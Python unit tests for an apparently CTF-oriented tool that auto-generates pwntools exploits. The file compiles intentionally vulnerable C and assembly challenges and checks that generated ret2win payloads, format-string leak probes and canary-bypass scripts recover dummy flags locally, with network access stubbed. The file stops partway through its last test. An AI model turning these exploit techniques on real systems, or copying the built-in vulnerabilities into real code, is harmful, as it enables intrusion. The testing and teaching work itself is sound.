import importlib.util
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

MODULE_PATH = Path(__file__).resolve().parents[1] / "minstrel-binerio.py"
spec = importlib.util.spec_from_file_location("binerio", MODULE_PATH)
binerio = importlib.util.module_from_spec(spec)
assert spec.loader is not None
spec.loader.exec_module(binerio)


class BinerioTests(unittest.TestCase):
    def test_cli_smoke_and_research_examples_parse(self):
        root = Path(__file__).resolve().parents[2]
        script = root / "minstrel-binerio" / "minstrel-binerio.py"
        help_result = subprocess.run([sys.executable, str(script), "--help"], capture_output=True, text=True, timeout=5)
        version_result = subprocess.run([sys.executable, str(script), "--version"], capture_output=True, text=True, timeout=5)
        self.assertEqual(help_result.returncode, 0, help_result.stderr)
        self.assertIn("{analyze,scaffold,solve,tools}", help_result.stdout)
        self.assertEqual(version_result.returncode, 0, version_result.stderr)
        self.assertIn("Minstrel Binerio", version_result.stdout)
        research = (root / "minstrel-binerio" / "RESEARCH.md").read_text(encoding="utf-8")
        examples = re.findall(r"```python\n(.*?)\n```", research, re.S)
        self.assertGreaterEqual(len(examples), 5)
        for index, example in enumerate(examples, 1):
            compile(example, f"RESEARCH.md example {index}", "exec")

    @unittest.skipUnless(importlib.util.find_spec("pwn") and shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires pwntools, gcc and binutils")
    def test_generated_ret2win_and_format_probe_with_real_pwntools(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            ret = root / "ret2win"
            ret.mkdir()
            ret_source = ret / "ret.c"
            ret_source.write_text(
                '#include <stdio.h>\n'
                'void win(void){ puts("FLAG{real-pwntools-ret2win}"); }\n'
                'void vuln(void){ char b[32]; puts("Input:"); gets(b); }\n'
                'int main(void){ vuln(); return 0; }\n'
            )
            ret_output = ret / "exploit.py"
            binerio.solve_target(str(ret_source), str(ret_output))
            ret_run = subprocess.run([sys.executable, str(ret_output)], cwd=root, capture_output=True, text=True, timeout=8)
            self.assertEqual(ret_run.returncode, 0, ret_run.stderr)
            self.assertIn("FLAG{real-pwntools-ret2win}", ret_run.stdout)

            fmt = root / "format"
            fmt.mkdir()
            fmt_source = fmt / "format.c"
            fmt_source.write_text(
                '#include <stdio.h>\n'
                'int main(void){ char buf[1024], a[64], flag[64], b[64]; FILE *f;\n'
                'f=fopen("one.txt","r"); if(!f)return 1; fgets(a,64,f); fclose(f);\n'
                'f=fopen("flag.txt","r"); if(!f)return 1; fgets(flag,64,f); fclose(f);\n'
                'f=fopen("two.txt","r"); if(!f)return 1; fgets(b,64,f); fclose(f);\n'
                'puts("Give me your order and I will read it back:"); fflush(stdout);\n'
                'scanf("%1024s",buf); printf("Order: "); printf(buf); puts(""); return 0; }\n'
            )
            (fmt / "one.txt").write_text("synthetic menu item one\n")
            (fmt / "two.txt").write_text("synthetic menu item two\n")
            (fmt / "flag.txt").write_text("picoCTF{real_pwntools_fmt_local_dummy}\n")
            fmt_output = fmt / "probe.py"
            binerio.solve_target(str(fmt_source), str(fmt_output))
            fmt_run = subprocess.run([sys.executable, str(fmt_output)], cwd=root, capture_output=True, text=True, timeout=20)
            self.assertEqual(fmt_run.returncode, 0, fmt_run.stderr)
            self.assertIn("picoCTF{real_pwntools_fmt_local_dummy}", fmt_run.stdout)

    def test_tui_launcher_and_graphi_style_workspace_panels(self):
        root = Path(__file__).resolve().parents[2]
        launcher = root / "minstrel-binerio" / "minstrel-binerio"
        run = subprocess.run([str(launcher)], input="q\n", capture_output=True, text=True, timeout=5)
        self.assertEqual(run.returncode, 0, run.stderr)
        self.assertIn("MINSTREL Binerio", run.stdout)
        self.assertIn("PWN PLAYBOOKS", run.stdout)
        self.assertIn("INSTALL / QUICK START", run.stdout)
        from io import StringIO
        from unittest.mock import patch
        capture = StringIO()
        with patch.object(binerio.sys, "stdout", capture):
            binerio.render_tui(0)
        rendered = capture.getvalue()
        self.assertIn("MAIN WORKSPACE", rendered)
        self.assertIn("TOOLCHAIN", rendered)
        self.assertIn("NAVIGATION", rendered)
        visible = re.sub(r"\x1b\[[0-9;?]*[A-Za-z]", "", rendered)
        self.assertEqual({len(line) for line in visible.splitlines() if line}, {80})
        narrow = StringIO()
        with patch.object(binerio.shutil, "get_terminal_size", return_value=os.terminal_size((50, 18))), patch.object(binerio.sys, "stdout", narrow):
            binerio.render_tui(0)
        narrow_visible = re.sub(r"\x1b\[[0-9;?]*[A-Za-z]", "", narrow.getvalue())
        self.assertEqual({len(line) for line in narrow_visible.splitlines() if line}, {50})
        capture = StringIO()
        with patch("builtins.input", return_value="1"), patch.object(binerio.sys, "stdout", capture):
            selected = binerio.select_tui_option(binerio.PLAYBOOK_MENU, "PWN PLAYBOOKS")
        self.assertEqual(selected, 0)
        self.assertIn("BASIC BUFFER OVERFLOW", capture.getvalue())
        readme = (root / "minstrel-binerio" / "README.md").read_text(encoding="utf-8")
        self.assertIn("**The launcher to run.**", readme)
        self.assertIn("setup-minstrel-binerio.sh", readme)

    @unittest.skipUnless(os.name == "posix", "requires a POSIX pseudo-terminal")
    def test_tui_arrow_navigation_in_real_pty(self):
        import fcntl
        import pty
        import select as select_module
        import struct
        import termios
        import time

        root = Path(__file__).resolve().parents[2]
        launcher = root / "minstrel-binerio" / "minstrel-binerio"
        master, slave = pty.openpty()
        fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 24, 80, 0, 0))
        env = os.environ.copy()
        env["TERM"] = "xterm-256color"
        proc = subprocess.Popen([str(launcher)], stdin=slave, stdout=slave, stderr=slave, env=env, close_fds=True)
        os.close(slave)
        output = bytearray()

        def read_until(marker, timeout=3):
            deadline = time.monotonic() + timeout
            while marker not in output and time.monotonic() < deadline:
                ready, _, _ = select_module.select([master], [], [], 0.1)
                if ready:
                    try:
                        output.extend(os.read(master, 8192))
                    except OSError:
                        break
            return marker in output

        try:
            self.assertTrue(read_until(b"NAVIGATION"), "TUI did not render in the pseudo-terminal")
            # Browser/SSH terminals can split an arrow sequence across reads.
            # Delay beyond the old 120ms parser window, then use a modified CSI
            # sequence to ensure the full key is consumed as one navigation event.
            os.write(master, b"\x1b")
            time.sleep(0.18)
            os.write(master, b"[1;2B")
            selected_analyze = b"\x1b[48;5;52;1;97m  \xe2\x96\xb6 [02]  ANALYZE ELF"
            self.assertTrue(read_until(selected_analyze), "Down-arrow did not move the highlight to ANALYZE ELF")
            os.write(master, b"\r")
            self.assertTrue(read_until(b"Local ELF path >"), "Enter did not open the selected Analyze action")
            os.write(master, b"\x04")
            deadline = time.monotonic() + 3
            while proc.poll() is None and time.monotonic() < deadline:
                ready, _, _ = select_module.select([master], [], [], 0.1)
                if ready:
                    try:
                        output.extend(os.read(master, 8192))
                    except OSError:
                        break
            self.assertEqual(proc.poll(), 0, "TUI did not restore terminal/exit cleanly after EOF")
        finally:
            if proc.poll() is None:
                proc.kill()
                proc.wait(timeout=2)
            os.close(master)

    def test_remote_endpoint_validation(self):
        self.assertEqual(binerio.validated_endpoint("ctf.example.org", "31337"), ("ctf.example.org", 31337))
        for host, port in [("", 1), (" ctf.example.org", 1), ("ctf.example.org\n", 1), ("ctf.example.org", "abc"), ("ctf.example.org", 0), ("ctf.example.org", 65536)]:
            with self.subTest(host=host, port=port), self.assertRaises(ValueError):
                binerio.validated_endpoint(host, port)

    def test_generated_output_is_atomic_non_overwriting_and_symlink_safe(self):
        with tempfile.TemporaryDirectory() as temp:
            base = Path(temp)
            target = base / "generated.py"
            binerio.write_output(target, "first\n")
            self.assertEqual(target.read_text(), "first\n")
            with self.assertRaises(FileExistsError):
                binerio.write_output(target, "second\n")
            binerio.write_output(target, "second\n", force=True)
            self.assertEqual(target.read_text(), "second\n")
            victim = base / "victim.txt"
            victim.write_text("keep")
            link = base / "link.py"
            link.symlink_to(victim)
            with self.assertRaises(ValueError):
                binerio.write_output(link, "overwrite", force=True)
            self.assertEqual(victim.read_text(), "keep")

    def test_symbolic_result_script_is_standalone_and_valid_python(self):
        import ast
        payload = b"answer\n"
        script = binerio.symbolic_exploit_script(
            Path("/tmp/training-elf"), payload, "win", "ctf.example.invalid", 2222
        )
        ast.parse(script)
        self.assertIn("bytes.fromhex", script)
        self.assertIn("remote(HOST, PORT)", script)
        self.assertIn(payload.hex(), script)

    def test_strategy_notes_canary_and_pie(self):
        notes = binerio.strategy_for({
            "canary": True, "nx": "NX: enabled", "pie": True,
            "relro": "RELRO: full", "symbols": ["print_flag"],
        })
        joined = " ".join(notes)
        self.assertIn("canary", joined.lower())
        self.assertIn("PIE", joined)
        self.assertIn("Full RELRO", joined)
        self.assertIn("print_flag", joined)

    def test_scaffold_is_local_and_placeholder_only(self):
        with tempfile.TemporaryDirectory() as temp:
            binary = Path(temp) / "challenge"
            binary.write_bytes(b"dummy")
            output = Path(temp) / "solve.py"
            binerio.write_scaffold(binary, output)
            text = output.read_text()
            self.assertIn("process(context.binary.path)", text)
            self.assertIn("OFFSET = None", text)
            self.assertNotIn("remote(", text)
            self.assertTrue(os.access(output, os.X_OK))

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm") and shutil.which("stdbuf"), "requires gcc, binutils and stdbuf")
    def test_auto_solve_easy_gets_ret2win_source(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "chall.c"
            output = Path(temp) / "exploit.py"
            source.write_text(
                '#include <stdio.h>\n'
                'void win(void){ puts("FLAG{local-test}"); }\n'
                'int main(void){ char input[32]; puts("input:"); gets(input); return 0; }\n'
            )
            _, generated, offset, address, symbol = binerio.solve_source(
                str(source), str(output), ("ctf.example.invalid", 31337)
            )
            exploit = generated.read_text()
            ast.parse(exploit)
            self.assertEqual(offset, 40)
            self.assertGreater(address, 0)
            self.assertEqual(symbol, "win")
            self.assertIn("ctf.example.invalid", exploit)
            self.assertIn("HOST = ", exploit)
            self.assertIn("remote(HOST, PORT)", exploit)
            self.assertIn("b\"A\" * OFFSET + p64(WIN)", exploit)
            binary = next((Path(temp) / ".binerio-build").glob("chall-*.elf"))
            info, _ = binerio.analyze(binary)
            self.assertEqual(info["nx"], "NX: enabled")
            self.assertFalse(info["canary"])
            payload = b"A" * offset + address.to_bytes(8, "little") + b"\n"
            run = subprocess.run(["stdbuf", "-o0", str(binary)], input=payload, capture_output=True)
            self.assertIn(b"FLAG{local-test}", run.stdout)
            fake_pwn = Path(temp) / "pwn.py"
            fake_pwn.write_text('''import os, subprocess, sys, types, struct\ncontext = types.SimpleNamespace()\ndef p64(value): return struct.pack("<Q", value)\nclass Tube:\n    def __init__(self, path): self.path = path; self.output = b""\n    def sendline(self, data): self.output = subprocess.run(["stdbuf", "-o0", self.path], input=data+b"\\n", stdout=subprocess.PIPE, stderr=subprocess.STDOUT).stdout\n    def interactive(self): sys.stdout.buffer.write(self.output)\ndef process(path): return Tube(path)\ndef remote(host, port): return Tube(os.environ["LOCAL_ELF"])\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(Path(temp))
            env["LOCAL_ELF"] = str(binary)
            generated_run = subprocess.run([sys.executable, str(generated)], env=env, capture_output=True, timeout=5)
            self.assertEqual(generated_run.returncode, 0, generated_run.stderr)
            self.assertIn(b"FLAG{local-test}", generated_run.stdout)
            malformed_args = subprocess.run(
                [sys.executable, str(generated), "HOST_ONLY"], env=env,
                capture_output=True, timeout=5,
            )
            self.assertNotEqual(malformed_args.returncode, 0)
            self.assertIn(b"Usage:", malformed_args.stderr)
            _, from_elf, elf_offset, _, _ = binerio.solve_target(
                str(binary), str(Path(temp) / "from-elf.py"), ("ctf.example.invalid", 31337)
            )
            self.assertEqual(elf_offset, offset)
            self.assertTrue(from_elf.is_file())

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_auto_solve_oversized_read(self):
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "read_chall.c"
            source.write_text(
                '#include <unistd.h>\n#include <stdio.h>\n'
                'void win(void){ puts("FLAG{read-test}"); }\n'
                'int main(void){ char input[16]; read(0,input,128); return 0; }\n'
            )
            _, generated, offset, _, _ = binerio.solve_target(
                str(source), str(Path(temp) / "read-exploit.py")
            )
            self.assertEqual(offset, 24)
            self.assertIn("p64(WIN)", generated.read_text())

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_auto_selects_read_only_format_string_probe(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "fmt.c"
            output = Path(temp) / "fmt-exploit.py"
            source.write_text(
                '#include <stdio.h>\n'
                'int main(void){ char buf[1024], secret1[64], flag[64], secret2[64]; FILE *fd;\n'
                'fd=fopen("secret-menu-item-1.txt","r"); if(!fd) return 1; fgets(secret1,64,fd); fclose(fd);\n'
                'fd=fopen("flag.txt","r"); if(!fd) return 1; fgets(flag,64,fd); fclose(fd);\n'
                'fd=fopen("secret-menu-item-2.txt","r"); if(!fd) return 1; fgets(secret2,64,fd); fclose(fd);\n'
                'puts("Give me your order and I will read it back:"); fflush(stdout);\n'
                'scanf("%1024s",buf); printf(buf); puts(""); return 0; }\n'
            )
            (Path(temp) / "secret-menu-item-1.txt").write_text("Secret menu one\n")
            (Path(temp) / "flag.txt").write_text("picoCTF{fmt_stack_leak}\n")
            (Path(temp) / "secret-menu-item-2.txt").write_text("Secret menu two\n")
            _, generated, offset, address, strategy = binerio.solve_target(
                str(source), str(output)
            )
            script = generated.read_text()
            ast.parse(script)
            self.assertIsNone(offset)
            self.assertIsNone(address)
            self.assertIn("format-string leak probe", strategy)
            self.assertIn("process(BINARY, cwd=LOCAL_CWD)", script)
            self.assertIn("%p", script)
            self.assertIn("BATCH_SIZE = 32", script)
            self.assertNotIn("%n", script)
            # Execute the real generated probe against a local binary, with only
            # the pwntools transport API stubbed (no network or synthetic leaks).
            fake_pwn = Path(temp) / "pwn.py"
            fake_pwn.write_text('''import subprocess, types\ncontext = types.SimpleNamespace()\nclass Tube:\n    def __init__(self, path, **kwargs): self.proc = subprocess.Popen([path], cwd=kwargs.get("cwd"), stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\n    def sendline(self, data): self.proc.stdin.write(data + b"\\n")\n    def recvall(self, timeout=None): return self.proc.communicate(timeout=timeout)[0]\n    def close(self):\n        if self.proc.poll() is None: self.proc.kill()\ndef process(path, **kwargs): return Tube(path, **kwargs)\ndef remote(host, port): raise RuntimeError("network access forbidden in this test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(Path(temp))
            run = subprocess.run([sys.executable, str(generated)], env=env, capture_output=True, text=True, timeout=15, cwd=temp)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn("Possible flag: picoCTF{fmt_stack_leak}", run.stdout)
            self.assertEqual(binerio.detect_format_string_sink(source), "buf")
            source.write_text('#include <stdio.h>\nvoid safe(char *x){ printf("%s", x); }\n')
            self.assertIsNone(binerio.detect_format_string_sink(source))

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_staged_heap_pointer_format_string_solver(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            source = root / "memory.c"
            binary = root / "memory"
            output = root / "exploit.py"
            source.write_text(
                '#include <stdio.h>\n#include <stdlib.h>\n#include <fcntl.h>\n'
                '#include <unistd.h>\n#include <string.h>\n'
                'void banner(void){ puts("ITS MEMORY TIME"); }\n'
                'void wrongg(void){ puts("nopeee"); exit(1); }\n'
                'void win(void){ system("cat flag.txt"); }\n'
                'int main(int argc,char **argv){ int tes[100]; int *haha_crazy[100];\n'
                'banner(); char *brochamporado=malloc(4096); int secret_fd=open("secret.txt",O_RDONLY);\n'
                'read(secret_fd,brochamporado,4096); char input[16];\n'
                'for(int i=0;i<100;i++){ tes[i]=i; haha_crazy[i]=&tes[i]; }\n'
                'while(1){ printf("> "); fgets(input,16,stdin); printf(input); '
                'if(strncmp(input,"enough",6)==0) break; }\n'
                'void *ptr; printf("QUESTION NO 1: "); scanf("%p",&ptr); '
                'while(getchar()!=\'\\n\'); if(ptr!=brochamporado) wrongg();\n'
                'printf("QUESTION NO 2: "); fgets(input,16,stdin); '
                'if(strncmp(input,brochamporado,6)) wrongg();\n'
                'printf("QUESTION NO 3: "); scanf("%p",&ptr); '
                'if(ptr!=haha_crazy[10]) wrongg(); win(); return 0; }\n'
                '__attribute__((constructor)) void init(void){ setbuf(stdin,NULL); '
                'setbuf(stdout,NULL); setbuf(stderr,NULL); }\n'
            )
            (root / "secret.txt").write_text("dummyy")
            (root / "flag.txt").write_text("FLAG{staged-fsb-local}\n")
            subprocess.run(["gcc", "-O0", "-fno-stack-protector", "-o", str(binary), str(source)], check=True, capture_output=True)
            plan = binerio.multistage_heap_fsb_plan(source, binary)
            self.assertEqual((plan["heap_arg"], plan["q3_arg"]), (164, 22))
            self.assertEqual(bytes.fromhex(plan["secret_hex"]), b"dummyy")
            _, generated, offset, address, strategy = binerio.solve_target(
                str(source), str(output), binary_value=str(binary)
            )
            self.assertIsNone(offset)
            self.assertIsNone(address)
            self.assertIn("staged heap-pointer format-string solver", strategy)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn("HEAP_ARG = 164", script)
            self.assertIn("Q3_ARG = 22", script)
            fake_pwn = root / "pwn.py"
            fake_pwn.write_text('''import subprocess, types\ncontext = types.SimpleNamespace()\nclass Tube:\n    def __init__(self, path, **kwargs): self.p = subprocess.Popen([path], cwd=kwargs.get("cwd"), stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\n    def recvuntil(self, marker):\n        data = bytearray()\n        while not data.endswith(marker):\n            c = self.p.stdout.read(1)\n            if not c: raise EOFError(bytes(data))\n            data.extend(c)\n        return bytes(data)\n    def recvline(self):\n        data = self.p.stdout.readline()\n        if not data: raise EOFError(data)\n        return data\n    def sendline(self, data): self.p.stdin.write(data + b"\\n"); self.p.stdin.flush()\n    def recvall(self, timeout=None): return self.p.communicate(timeout=timeout)[0]\ndef process(path, **kwargs): return Tube(path, **kwargs)\ndef remote(host, port): raise RuntimeError("network disabled in test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(root)
            run = subprocess.run([sys.executable, str(generated)], env=env, cwd=root, capture_output=True, timeout=10)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn(b"FLAG{staged-fsb-local}", run.stdout)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_basic_argv_overflow_triggers_flag_signal_handler(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            source = root / "overflow0.c"
            binary = root / "vuln"
            output = root / "overflow0.py"
            source.write_text(r'''#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
char flag[64];
void sigsegv_handler(int sig){ fprintf(stderr,"%s\\n",flag); fflush(stderr); exit(1); }
void vuln(char *input){ char buf[16]; strcpy(buf,input); }
int main(int argc,char **argv){ FILE *f=fopen("flag.txt","r"); if(!f)return 1; fgets(flag,64,f); signal(SIGSEGV,sigsegv_handler); if(argc>1){vuln(argv[1]); puts("returned safely");} return 0; }
''')
            (root / "flag.txt").write_text("picoCTF{basic_bof_local_dummy}\\n")
            subprocess.run(["gcc", "-O0", "-fno-stack-protector", "-fno-pie", "-no-pie", "-o", str(binary), str(source)], check=True, capture_output=True)
            plan = binerio.sigsegv_argument_overflow_plan(source, binary)
            self.assertEqual((plan["buffer_size"], plan["input_length"]), (16, 128))
            _, generated, offset, address, strategy = binerio.solve_target(str(source), str(output), binary_value=str(binary))
            self.assertIsNone(offset)
            self.assertIsNone(address)
            self.assertIn("explicit SIGSEGV flag handler", strategy)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn('process([BINARY, b"A" * INPUT_LENGTH]', script)
            fake_pwn = root / "pwn.py"
            fake_pwn.write_text('''import subprocess, types\ncontext = types.SimpleNamespace()\nclass Tube:\n    def __init__(self, args, **kwargs): self.p = subprocess.Popen(args, cwd=kwargs.get("cwd"), stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\n    def recvall(self, timeout=None): return self.p.communicate(timeout=timeout)[0]\ndef process(args, **kwargs): return Tube(args, **kwargs)\ndef remote(*args): raise RuntimeError("network disabled in test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(root)
            run = subprocess.run([sys.executable, str(generated)], cwd=root, env=env, capture_output=True, timeout=8)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn(b"picoCTF{basic_bof_local_dummy}", run.stdout)
            if importlib.util.find_spec("pwn"):
                real_run = subprocess.run([sys.executable, str(generated)], cwd=root, capture_output=True, timeout=8)
                self.assertEqual(real_run.returncode, 0, real_run.stderr)
                self.assertIn(b"picoCTF{basic_bof_local_dummy}", real_run.stdout)

    @unittest.skipUnless(shutil.which("as") and shutil.which("ld") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires binutils")
    def test_i386_pico_ret2win_and_constant_arguments(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            assembly = root / "pico32.s"
            obj = root / "pico32.o"
            binary = root / "vuln"
            output = root / "exploit.py"
            assembly.write_text(
                '.section .text\n.globl _start\n_start:\n    call vuln\n'
                '    mov $1, %eax\n    xor %ebx, %ebx\n    int $0x80\n'
                'win:\n    push %ebp\n    mov %esp, %ebp\n'
                '    cmpl $0xcafef00d, 8(%ebp)\n    jne fail\n'
                '    cmpl $0xf00df00d, 12(%ebp)\n    jne fail\n'
                '    mov $4, %eax\n    mov $1, %ebx\n    mov $flagmsg, %ecx\n'
                '    mov $flaglen, %edx\n    int $0x80\n'
                'fail:\n    mov $1, %eax\n    xor %ebx, %ebx\n    int $0x80\n'
                'vuln:\n    push %ebp\n    mov %esp, %ebp\n    sub $0x74, %esp\n'
                '    lea -0x6c(%ebp), %eax\n    push %eax\n    call gets\n'
                '    add $4, %esp\n    leave\n    ret\n'
                'gets:\n    push %ebp\n    mov %esp, %ebp\n    mov 8(%ebp), %ecx\n'
                '    mov $3, %eax\n    xor %ebx, %ebx\n    mov $128, %edx\n'
                '    int $0x80\n    leave\n    ret\n'
                '.section .rodata\nflagmsg:\n    .ascii "FLAG{real_i386_pwn_success}\\n"\n'
                'flagend:\n.equ flaglen, flagend-flagmsg\n'
            )
            subprocess.run(["as", "--32", "-o", str(obj), str(assembly)], check=True, capture_output=True)
            subprocess.run(["ld", "-m", "elf_i386", "-o", str(binary), str(obj)], check=True, capture_output=True)
            _, generated, offset, address, symbol = binerio.solve_target(str(binary), str(output))
            self.assertEqual((offset, symbol), (112, "win"))
            self.assertGreater(address, 0)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn("context.arch = 'i386'", script)
            self.assertIn("p32(WIN)", script)
            self.assertIn("WIN_ARGS = [3405705229, 4027445261]", script)
            self.assertIn("payload += p32(0)", script)
            if importlib.util.find_spec("pwn"):
                real_run = subprocess.run([sys.executable, str(generated)], cwd=root, capture_output=True, timeout=8)
                self.assertEqual(real_run.returncode, 0, real_run.stderr)
                self.assertIn(b"FLAG{real_i386_pwn_success}", real_run.stdout)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_pico_static_file_canary_restored_and_ret2win(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            source = root / "canary.c"
            binary = root / "canary"
            output = root / "canary-exploit.py"
            source.write_text(r'''#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#define BUFSIZE 64
#define CANARY_SIZE 4
char global_canary[CANARY_SIZE];
void win(void){ puts("FLAG{known-file-canary-local}"); }
void read_canary(void){ FILE *f=fopen("canary.txt","r"); fread(global_canary,1,CANARY_SIZE,f); fclose(f); }
void vuln(void){ char canary[CANARY_SIZE]; char buf[BUFSIZE]; char length[BUFSIZE]; int count; int x=0;
memcpy(canary,global_canary,CANARY_SIZE);
printf("How Many Bytes will You Write Into the Buffer?\n> ");
while(x<BUFSIZE){ read(0,length+x,1); if(length[x]=='\n') break; x++; }
sscanf(length,"%d",&count); printf("Input> "); read(0,buf,count);
if(memcmp(canary,global_canary,CANARY_SIZE)){ puts("Stack Smashing Detected"); exit(1); }
puts("Ok... Now Where's the Flag?"); }
int main(void){ setbuf(stdin,NULL); setbuf(stdout,NULL); read_canary(); vuln(); return 0; }
''')
            (root / "canary.txt").write_bytes(b"BiRd\n")
            (root / "flag.txt").write_text("FLAG{known-file-canary-local}\n")
            subprocess.run(["gcc", "-O0", "-fno-stack-protector", "-fno-pie", "-no-pie", "-o", str(binary), str(source)], check=True, capture_output=True)
            plan = binerio.canary_file_overwrite_plan(source, binary)
            self.assertEqual((plan["arch"], bytes.fromhex(plan["canary"])), ("amd64", b"BiRd"))
            self.assertGreaterEqual(plan["return_offset"], plan["canary_offset"] + 4)
            _, generated, offset, address, strategy = binerio.solve_target(
                str(source), str(output)
            )
            self.assertIsNone(offset)
            self.assertIsNone(address)
            self.assertIn("known-file canary", strategy)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn("CANARY = bytes.fromhex('42695264')", script)
            fake_pwn = root / "pwn.py"
            fake_pwn.write_text('''import subprocess, types\ncontext = types.SimpleNamespace()\ndef p64(value): return value.to_bytes(8,"little")\nclass Tube:\n    def __init__(self, path, **kwargs): self.p = subprocess.Popen([path], cwd=kwargs.get("cwd"), stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\n    def recvuntil(self, marker):\n        data=bytearray()\n        while not data.endswith(marker):\n            c=self.p.stdout.read(1)\n            if not c: raise EOFError(bytes(data))\n            data.extend(c)\n        return bytes(data)\n    def sendline(self, data): self.p.stdin.write(data+b"\\n"); self.p.stdin.flush()\n    def send(self, data): self.p.stdin.write(data); self.p.stdin.flush()\n    def recvall(self, timeout=None): return self.p.communicate(timeout=timeout)[0]\ndef process(path, **kwargs): return Tube(path, **kwargs)\ndef remote(*args): raise RuntimeError("network disabled in test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(root)
            run = subprocess.run([sys.executable, str(generated)], env=env, cwd=root, capture_output=True, timeout=8)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn(b"FLAG{known-file-canary-local}", run.stdout)
            if importlib.util.find_spec("pwn"):
                real_run = subprocess.run([sys.executable, str(generated)], cwd=root, capture_output=True, timeout=8)
                self.assertEqual(real_run.returncode, 0, real_run.stderr)
                self.assertIn(b"FLAG{known-file-canary-local}", real_run.stdout)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_symbolic_solver_fallback_with_stub_engine(self):
        import types
        from unittest.mock import patch
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "symbolic.c"
            binary = Path(temp) / "symbolic"
            source.write_text('#include <stdio.h>\nvoid win(void){ puts("ok"); }\nint main(void){ return 0; }\n')
            subprocess.run(["gcc", "-no-pie", "-o", str(binary), str(source)], check=True, capture_output=True)
            nm = subprocess.run(["nm", "-n", str(binary)], check=True, capture_output=True, text=True).stdout
            target_address = int(next(line.split()[0] for line in nm.splitlines() if line.endswith(" T win")), 16)

            class State:
                def __init__(self, addr=0):
                    self.addr = addr
                    self.options = set()
                    self.solver = types.SimpleNamespace(eval=lambda _var, cast_to: b"A" * 32)
            class Manager:
                def __init__(self): self.active = [State()]
                def step(self): self.active = [State(target_address)]
            class Factory:
                def full_init_state(self, **_kwargs): return State()
                def simulation_manager(self, _state): return Manager()
            class Project:
                def __init__(self, *_args, **_kwargs):
                    self.loader = types.SimpleNamespace(find_symbol=lambda name: types.SimpleNamespace(rebased_addr=target_address) if name == "win" else None)
                    self.factory = Factory()
            angr_stub = types.SimpleNamespace(
                Project=Project,
                SimFileStream=lambda **_kwargs: object(),
                options=types.SimpleNamespace(ZERO_FILL_UNCONSTRAINED_MEMORY=1, ZERO_FILL_UNCONSTRAINED_REGISTERS=2),
            )
            claripy_stub = types.SimpleNamespace(
                BVS=lambda *args, **kwargs: object(),
                BVV=lambda *args, **kwargs: object(),
                Concat=lambda *args: object(),
            )
            with patch.dict("sys.modules", {"angr": angr_stub, "claripy": claripy_stub}):
                payload, symbol = binerio.symbolic_payload(binary, timeout_seconds=2)
            self.assertEqual(symbol, "win")
            self.assertEqual(payload, b"A" * 32 + b"\n")

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_solver_refuses_pie_and_canary_protected_binary(self):
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "protected.c"
            binary = Path(temp) / "protected"
            source.write_text(
                '#include <stdio.h>\n'
                'void win(void){ puts("FLAG{protected}"); }\n'
                'int main(void){ char input[32]; gets(input); return 0; }\n'
            )
            subprocess.run(["gcc", "-fPIE", "-pie", "-fstack-protector-all", "-o", str(binary), str(source)], check=True, capture_output=True)
            with self.assertRaisesRegex(RuntimeError, "PIE is enabled"):
                binerio.find_ret2win(binary)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm") and shutil.which("stdbuf"), "requires gcc, binutils and stdbuf")
    def test_auto_solve_basic_neighbor_stack_value_overwrite(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "key_overwrite.c"
            output = Path(temp) / "key-exploit.py"
            source.write_text(
